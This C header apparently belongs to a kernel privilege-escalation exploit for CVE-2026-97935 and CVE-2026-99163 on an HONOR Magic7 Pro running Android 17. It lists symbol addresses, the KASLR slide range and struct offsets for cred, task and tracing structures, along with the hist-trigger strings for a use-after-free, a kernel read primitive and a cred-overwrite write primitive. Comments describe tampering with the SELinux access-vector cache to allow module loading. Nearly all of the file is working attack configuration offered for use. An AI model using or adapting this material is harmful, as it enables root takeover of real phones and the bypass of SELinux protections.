/* target.h — CVE-2026-97935 (+ CVE-2026-99163 read) per-build constants
 *
 * Target: HONOR PTP-AN10 (Magic7 Pro), MagicOS 11 / Android 17 (6.6.139-g160 port)
 *   kernel release: 6.6.139-android15-8-g160d27909d27-abogki586174352-4k
 *   boot image:     bootimg-11.0.0.125 (vmlinux-6.6.139.elf / btf-6.6.139.bin)
 */
#ifndef CVE97935_TARGET_H
#define CVE97935_TARGET_H

#define TARGET_RELEASE "6.6.139-android15-8-g160d27909d27-abogki586174352-4k"

/* KASLR: 2 MiB aligned; observed slides up to ~0x28e4_000000 */
#define TARGET_SLIDE_ALIGN 0x200000ULL
#define TARGET_SLIDE_MAX   0x4000000000ULL

/* ---- link-time symbol addresses (_text = 0xffffffc080000000) --------- */
#define LINK_TEXT            0xffffffc080000000ULL
#define LINK_NAMED_TRIGGERS  0xffffffc082239140ULL
#define LINK_INIT_PID_NS     0xffffffc0821b0038ULL
#define LINK_INIT_CRED       0xffffffc0821b0590ULL
#define LINK_SELINUX_STATE   0xffffffc0823db420ULL
#define LINK_GLOBAL_TRACE    0xffffffc082236fb0ULL  /* struct trace_array global_trace */

/* ---- task/files/fdtable -> socket -> sk_buff (BTF 6.6.139) ----------- */
#define TASK_FILES           0x860U
#define FILES_STRUCT_FDT     0x20U
#define FDT_FD               0x08U
#define FILE_PRIVATE_DATA    0xd8U
#define SOCKET_SK            0x18U
#define SOCK_RECV_QUEUE      0xd8U
#define SKB_DATA_PTR         0xd8U
/* 6.6.139: no sig_enforce symbol (MODULE_SIG_FORCE not set) -> pure mode */

/* tracefs kmem:kmem_cache_alloc call_site of k_itimer (do_timer_create+0x90, ret after bl) */
#define LINK_ALLOC_TIMER     0xffffffc0803cd5f8ULL
#define TIMER_OBJ_BYTES      264U

/* ---- struct event_trigger_data (0x70, kmalloc-128) ------------------- */
#define ETD_SIZE             0x70U
#define ETD_REF              0x08U
#define ETD_FLAGS            0x0cU
#define ETD_PRIVATE_DATA     0x30U
#define ETD_LIST             0x40U
#define ETD_NAME             0x50U
#define ETD_NAMED_LIST       0x58U
#define ETD_NAMED_DATA       0x68U

/* ---- struct hist_trigger_data (0x7e8, kmalloc-2k) -------------------- */
#define HTD_SIZE             0x7e8U
#define HTD_FIELDS           0x000U
#define HTD_N_VALS           0x0b0U
#define HTD_N_KEYS           0x0b4U
#define HTD_N_FIELDS         0x0b8U
#define HTD_N_VARS           0x0bcU
#define HTD_N_VAR_STR        0x0c0U
#define HTD_KEY_SIZE         0x0c4U
#define HTD_SORT_KEYS        0x0c8U
#define HTD_N_SORT_KEYS      0x0d8U
#define HTD_EVENT_FILE       0x0e0U
#define HTD_ATTRS            0x0e8U
#define HTD_MAP              0x0f0U
#define HTD_ENABLE_TS        0x0f8U
#define HTD_VAR_REFS         0x100U
#define HTD_N_VAR_REFS       0x180U
#define HTD_ACTIONS          0x188U
#define HTD_N_ACTIONS        0x1c8U
#define HTD_FIELD_VARS       0x1d0U
#define HTD_N_FIELD_VARS     0x3d0U

/* ---- struct hist_field (0xa8, kmalloc-192) --------------------------- */
#define HF_SIZE              0xa8U
#define HF_FIELD             0x00U
#define HF_FLAGS             0x08U
#define HF_FN_NUM            0x38U
#define HF_SIZE_OFF          0x40U
#define HF_OFFSET            0x44U
#define HF_IS_SIGNED         0x48U
#define HF_VAR_NAME          0x50U
#define HF_VAR_HIST_DATA     0x58U
#define HF_VAR_IDX           0x60U
#define HF_CONSTANT          0x98U

/* enum hist_field_fn */
#define HF_FN_CONST          3U

/* hist field flags */
#define HF_FL_HITCOUNT       0x1U
#define HF_FL_KEY            0x2U
#define HF_FL_VAR            0x1000U

/* ---- struct ftrace_event_field (0x38) -------------------------------- */
#define FEF_SIZE             0x38U
#define FEF_NAME             0x10U
#define FEF_TYPE             0x18U
#define FEF_SIZE_OFF         0x28U
#define FEF_IS_SIGNED        0x2cU

/* ---- struct tracing_map (0xc8) --------------------------------------- */
#define TM_KEY_SIZE          0x00U
#define TM_MAP_BITS          0x04U
#define TM_MAP_SIZE          0x08U
#define TM_MAX_ELTS          0x0cU
#define TM_NEXT_ELT          0x10U
#define TM_ELTS              0x18U
#define TM_MAP               0x20U
#define TM_OPS               0x28U
#define TM_HITS              0xb8U

/* struct tracing_map_array (0x20; 6.6.139 adds entries_per_page@0) */
#define TMA_ENTRIES_PER_PAGE 0x00U
#define TMA_ENTRY_SIZE_SHIFT 0x04U
#define TMA_ENTRY_SHIFT      0x08U
#define TMA_ENTRY_MASK       0x0cU
#define TMA_N_PAGES          0x10U
#define TMA_PAGES            0x18U

/* struct tracing_map_entry (0x10) */
#define TME_KEY              0x00U
#define TME_VAL              0x08U

/* struct tracing_map_elt (0x30) */
#define TE_MAP               0x00U
#define TE_FIELDS            0x08U
#define TE_VARS              0x10U
#define TE_VAR_SET           0x18U
#define TE_KEY               0x20U
#define TE_PRIVATE_DATA      0x28U

/* ---- task / pid / xarray --------------------------------------------- */
#define TASK_REAL_CRED       0x818U
#define TASK_CRED            0x820U
#define TASK_COMM            0x830U
#define TASK_PID_LINKS       0x688U

#define PID_TASKS            0x010U

#define PIDNS_IDR_XA_HEAD    0x008U  /* init_pid_ns.idr.idr_rt.xa_head */

#define XA_CHUNK_SHIFT       6
#define XA_CHUNK_SIZE        64
#define XA_NODE_SHIFT        0x000U
#define XA_NODE_SLOTS        0x028U

#define CRED_SECURITY        0x80U

/* ---- enforcing=1 path: struct cred (live BTF 6.6.139, size 0xb8) ------ */
#define CRED_UID_BLOCK       0x08U  /* uid,gid,suid,sgid (4 x u32) */
#define CRED_EUID_BLOCK      0x18U  /* euid,egid,fsuid,fsgid (4 x u32) */
#define CRED_CAP_PERMITTED   0x38U  /* cap_permitted; cap_effective @0x40 */
#define CRED_CAP_FULL        0x1ffffffffffULL /* CAP_LAST_CAP=40, all 41 bits */

/* ---- enforcing=1 path: SELinux AVC (kernel classmap values) -----------
 * Verified against vmlinux-6.6.139.elf disassembly:
 *   selinux_kernel_module_from_file(NULL): tclass=4, requested=0x20
 *   cred_has_capability(initns):           tclass=5, av=1<<cap
 * The shipped kernel's avc_hash is the murmur3-style hash (constants
 * 0xcc9e2d51/0x1b873593/0xe6546b64 in avc_has_perm_noaudit), not the XOR
 * form in the 6.6.139 source; slots[512] live at selinux_avc+0x8. */
#define LINK_SELINUX_AVC     0xffffffc0823d9c00ULL  /* struct selinux_avc */
#define AVC_CACHE_OFF        0x8U    /* selinux_avc.avc_cache.slots[0] */
#define AVC_NODE_LIST_OFF    0x28U   /* avc_node.list (hlist_node) */
#define AVC_NODE_TC_OFF      0x8U    /* ae.tclass(2)+pad+avd.allowed(4)+auditallow+auditdeny */
#define AVC_SLOTS            512U
#define SECCLASS_SYSTEM_K      4U
#define SECCLASS_CAPABILITY_K  5U
#define SYSTEM_MODULE_LOAD_BIT 0x20U
#define CAP_SYS_MODULE_BIT     0x10000U /* CAP_TO_MASK(CAP_SYS_MODULE=16) */

/* ---- struct trace_array (0x140) -------------------------------------- */
#define TA_HIST_VARS         0x128U  /* list_head of hist_var_data */

/* ---- relay: synth event + hist read trigger -------------------------- */
#define SYNTH_NAME           "kst"
#define SYNTH_EVENT_DEF      "kst char[] st"
#define SYNTH_FIELD          "st"

/* The 99163 read trigger.  The synth event name must be >= 2 chars because
 * parse_action_params() rejects params with strlen < 2.
 * size=128 keeps the per-parse tracing_map tiny (128 elts instead of 2048):
 * every kread does remove+add of this trigger, and the smaller map cuts the
 * parse cost (and the S1->S4 window where named_triggers points at freed D)
 * by ~16x. */
#define READ_TRIGGER_FMT \
	"hist:keys=common_pid:x=size-size+0x%llx:size=128:onchange($x).trace(" SYNTH_NAME ", $x)\n"
#define READ_TRIGGER_RM \
	"!hist:keys=common_pid:x=size-size+0x0:size=128:onchange($x).trace(" SYNTH_NAME ", $x)\n"

/* T2: named trigger with TWO value fields (x0 -> var.idx 0, x1 -> var.idx 1)
 * + pid filter.  Firing with fake H where elt->vars = T writes value0 at T and
 * value1 at T+8 (so real_cred + cred can be written in one shot). */
#define T2_TRIGGER_FMT \
	"hist:name=foo:keys=common_pid:x0=common_pid:x1=common_pid if common_pid == %d\n"
#define S1_UAF_TRIGGER \
	"hist:name=foo:keys=common_pid:ts=common_timestamp:size=128:clock=bogus\n"

#endif /* CVE97935_TARGET_H */
